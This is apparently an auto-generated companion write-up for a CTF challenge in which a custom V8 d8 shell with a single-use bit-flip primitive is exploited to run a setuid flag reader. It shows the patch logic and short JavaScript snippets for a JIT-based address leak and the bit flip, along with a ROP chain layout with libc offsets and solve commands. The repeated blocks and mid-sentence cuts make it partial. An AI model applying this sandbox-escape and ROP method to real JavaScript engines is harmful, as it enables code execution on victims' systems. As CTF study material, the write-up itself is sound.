# V8 motor

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FAC94D604A59C71B`
> Repository: hax1ng/the-few-chosen-ctf-2026
> Original path: pwn/v8-motor/README.md
> Source: https://github.com/hax1ng/the-few-chosen-ctf-2026/blob/05d15b328273d9b78e4d1a7f661c9691d075a513/pwn/v8-motor/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** The Few Chosen CTF 2026
**Difficulty:** 

## Description

We're handed a custom build of V8's d8 shell that adds one exotic global function: It flips exactly one bit at an address computed from a JavaScript object, and it may only be called once per process. The service accepts a JavaScript payload over the network, writes it to exp.js, and runs it with: The flag lives in /flag (mode 0400, owned by root). A setuid helper /rdflag (from readflag.c, chmod 4755) reads it for us — so the whole game is to get the d8 process to run /rdflag. The build recipe is fully reproducible from the files here: bitflip.patch is the diff applied on top of upstream V8's src/d8/, and args.gn is the GN build config. The compiled artifacts (d8, snapshot_blob.bin, libc.so.6) are not committed — see the note at the bottom.

## Concept

Reproduce the documented solution for V8 motor and recover the flag.

## Objective

Reproduce the documented solution for V8 motor and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

docker

## Phases

### analysis: Initial Analysis

The interesting part of bitflip.patch (see the full diff in the repo) boils down to: Two constraints jump out: The offset must be a nonnegative finite integer (offset_number < 0 is rejected). We can only count *forward* from an object, never backward. The flip is only allowed if the final byte is outside the V8 sandbox. Corrupting an ordinary JS object (which lives *inside* the sandbox) is explicitly blocked. Picture the sandbox as a fenced yard. We pick a house inside the yard, count some dista

```cpp
uint64_t bit_offset = static_cast(offset_number);
Address target = object->address() + bit_offset / 8;

if (i_isolate->isolate_group()->sandbox()->Contains(target)) {  // V8_ENABLE_SANDBOX
    ThrowError(isolate, "invalid");
    return;
}

auto* byte = reinterpret_cast(target);
*byte ^= static_cast(1u << (bit_offset % 8));
```

### exploitation: Exploitation

The full runnable payload is exploit.js (deliberately minified — the +0x560 / 0x880 offsets are sensitive to the exact source layout, so don't reformat it). The launcher solve.py frames the payload as \n (matching run.sh) and retries failed ASLR layouts. 1. Warm up the anchor + build the Wasm copy primitive. 2. Parse the log and compute addresses. 3. The one bit that matters. Flip bit 47 (= bit 7 of byte 5) of the size at T + 0x880: 4. Derive the Wasm memory base and build addr offset helpers. N

```js
function anchor(a){return a+7}
for(let z=0;z<1000;z++)anchor(z);          // force JIT so it shows up in the code log
// ... instantiate the Memory64 module, grab exports.copy and a Uint8Array over page 0
C(0n,0n,0n);                                // one no-op copy to materialize the metadata
```

**Expected:** ret                    # stack alignment
pop rdi ; ret
address of "/rdflag"
system
exit
"/rdflag\0"
...
read     = libc + 0x114810      pop rdi  = libc + 0x2a3e5
environ  = libc + 0x222200      system   = libc + 0x50d70
ret      = libc + 0x29cd6       exit     = libc + 0x455f0

### exploitation: Exploitation (command 2)

The full runnable payload is exploit.js (deliberately minified — the +0x560 / 0x880 offsets are sensitive to the exact source layout, so don't reformat it). The launcher solve.py frames the payload as \n (matching run.sh) and retries failed ASLR layouts. 1. Warm up the anchor + build the Wasm copy primitive. 2. Parse the log and compute addresses. 3. The one bit that matters. Flip bit 47 (= bit 7 of byte 5) of the size at T + 0x880: 4. Derive the Wasm memory base and build addr offset helpers. N

```js
let L=d8.log.getAndStop();
// B = PIE base from DeoptimizationEntry_Eager - 0x1a4c000
// S = logged anchor address, A = S + 0x560  (real object bitFlip accepts)
// H = MemoryChunk[0], T = MemoryChunk[9]
```

**Expected:** ret                    # stack alignment
pop rdi ; ret
address of "/rdflag"
system
exit
"/rdflag\0"
...
read     = libc + 0x114810      pop rdi  = libc + 0x2a3e5
environ  = libc + 0x222200      system   = libc + 0x50d70
ret      = libc + 0x29cd6       exit     = libc + 0x455f0

### exploitation: Exploitation (command 3)

The full runnable payload is exploit.js (deliberately minified — the +0x560 / 0x880 offsets are sensitive to the exact source layout, so don't reformat it). The launcher solve.py frames the payload as \n (matching run.sh) and retries failed ASLR layouts. 1. Warm up the anchor + build the Wasm copy primitive. 2. Parse the log and compute addresses. 3. The one bit that matters. Flip bit 47 (= bit 7 of byte 5) of the size at T + 0x880: 4. Derive the Wasm memory base and build addr offset helpers. N

```js
bitFlip(anchor, (T + 0x880 + 0x5 - A) * 8 + 7);
```

**Expected:** ret                    # stack alignment
pop rdi ; ret
address of "/rdflag"
system
exit
"/rdflag\0"
...
read     = libc + 0x114810      pop rdi  = libc + 0x2a3e5
environ  = libc + 0x222200      system   = libc + 0x50d70
ret      = libc + 0x29cd6       exit     = libc + 0x455f0

### flag_recovery: Flag

<REDACTED_FLAG>

```bash
# Local reproduction (needs the committed patch/args.gn to build d8 first — see note below):
docker build -t v8motor-local .
./solve.py

# Remote:
./solve.py --host .challs.ctf.thefewchosen.com --port 1337 --ssl
```

**Expected:** [*] attempt 1/20
<REDACTED_FLAG>

## Lessons Learned

- One bit outside the sandbox beats a thousand inside it. V8's sandbox check blocks corrupting JS
- log-code + d8.log.getAndStop() is a free ASLR leak. The engine hands you builtin, code, and
- Nonnegative-only offset = ASLR gamble. The flip can't go backward, so retry until the trusted
- Hijack a live frame, not a stored pointer. Overwriting the saved return of the *currently running

## Source

- Repository: `hax1ng/the-few-chosen-ctf-2026`
- Path: `pwn/v8-motor/README.md`
- Commit: `05d15b328273d9b78e4d1a7f661c9691d075a513`
- URL: https://github.com/hax1ng/the-few-chosen-ctf-2026/blob/05d15b328273d9b78e4d1a7f661c9691d075a513/pwn/v8-motor/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
